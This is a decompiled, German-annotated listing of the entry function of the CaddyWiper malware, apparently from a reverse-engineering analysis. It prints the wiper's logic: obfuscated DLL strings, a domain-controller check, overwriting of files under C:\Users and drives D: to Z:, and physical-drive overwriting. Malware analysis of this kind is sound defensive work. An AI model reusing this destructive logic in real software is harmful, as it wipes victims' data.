/*
Entry Function von CaddyWiper
*/
void entry(void)

{
  uint local_6c;
  char netapi32dllstring [13];
  char cuserspath [12];
  char advapi32dllstring [13];
  int *outpbytebuffer_3c;
  code *PointerAufLoadLibraryA;
  char loadlibraryAstring [13];
  char DDirectoryPath [4];
  char kernel32dllstringmitnullen [26];
  
  PointerAufLoadLibraryA = (code *)0x0;
  kernel32dllstringmitnullen[0] = 'k'; //kernel32.dll string unterbrochen von Nullen
  kernel32dllstringmitnullen[1] = '\0';
  kernel32dllstringmitnullen[2] = 'e';
  kernel32dllstringmitnullen[3] = '\0';
  kernel32dllstringmitnullen[4] = 'r';
  kernel32dllstringmitnullen[5] = '\0';
  kernel32dllstringmitnullen[6] = 'n';
  kernel32dllstringmitnullen[7] = '\0';
  kernel32dllstringmitnullen[8] = 'e';
  kernel32dllstringmitnullen[9] = '\0';
  kernel32dllstringmitnullen[10] = 'l';
  kernel32dllstringmitnullen[0xb] = '\0';
  kernel32dllstringmitnullen[0xc] = '3';
  kernel32dllstringmitnullen[0xd] = '\0';
  kernel32dllstringmitnullen[0xe] = '2';
  kernel32dllstringmitnullen[0xf] = '\0';
  kernel32dllstringmitnullen[0x10] = '.';
  kernel32dllstringmitnullen[0x11] = '\0';
  kernel32dllstringmitnullen[0x12] = 'd';
  kernel32dllstringmitnullen[0x13] = '\0';
  kernel32dllstringmitnullen[0x14] = 'l';
  kernel32dllstringmitnullen[0x15] = '\0';
  kernel32dllstringmitnullen[0x16] = 'l';
  kernel32dllstringmitnullen[0x17] = '\0';
  kernel32dllstringmitnullen[0x18] = '\0';
  kernel32dllstringmitnullen[0x19] = '\0';
  builtin_strncpy(advapi32dllstring,"advapi32.dll",0xd); //advapi32.dll für Import
  builtin_strncpy(loadlibraryAstring,"LoadLibraryA",0xd); //Funktion LoadLibraryA für Import
  PointerAufLoadLibraryA =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllstringmitnullen,(byte *)loadlibraryAstring);
                         //Die aufgerufene Funktion gibt einen Pointer auf die übergebene Funktion in der DLL zurück
  builtin_strncpy(netapi32dllstring,"netapi32.dll",0xd);
  (*PointerAufLoadLibraryA)(netapi32dllstring);
  outpbytebuffer_3c = (int *)0x0;
  DsRoleGetPrimaryDomainInformation(0,1,&outpbytebuffer_3c); //Informationen über primäre Rolle des Geräts sammeln
  if (*outpbytebuffer_3c != 5) {
    (*PointerAufLoadLibraryA)(advapi32dllstring); //Laden von advapi32.dll
    builtin_strncpy(cuserspath,"C:\\Users",9);
    FUN_ÜberschreibenVonAnfangAllerFilesInOrdnernUndUnterordner(cuserspath);
    builtin_strncpy(DDirectoryPath,"D:\\",4);
    for (local_6c = 0; local_6c < 0x18; local_6c = local_6c + 1) {
      FUN_ÜberschreibenVonAnfangAllerFilesInOrdnernUndUnterordner(DDirectoryPath);
      DDirectoryPath[0] = DDirectoryPath[0] + '\x01';
    }
    FUN_1920BytesPhysicalDriveÜberschreibenFÜr9Drives();
  }
  return;
}

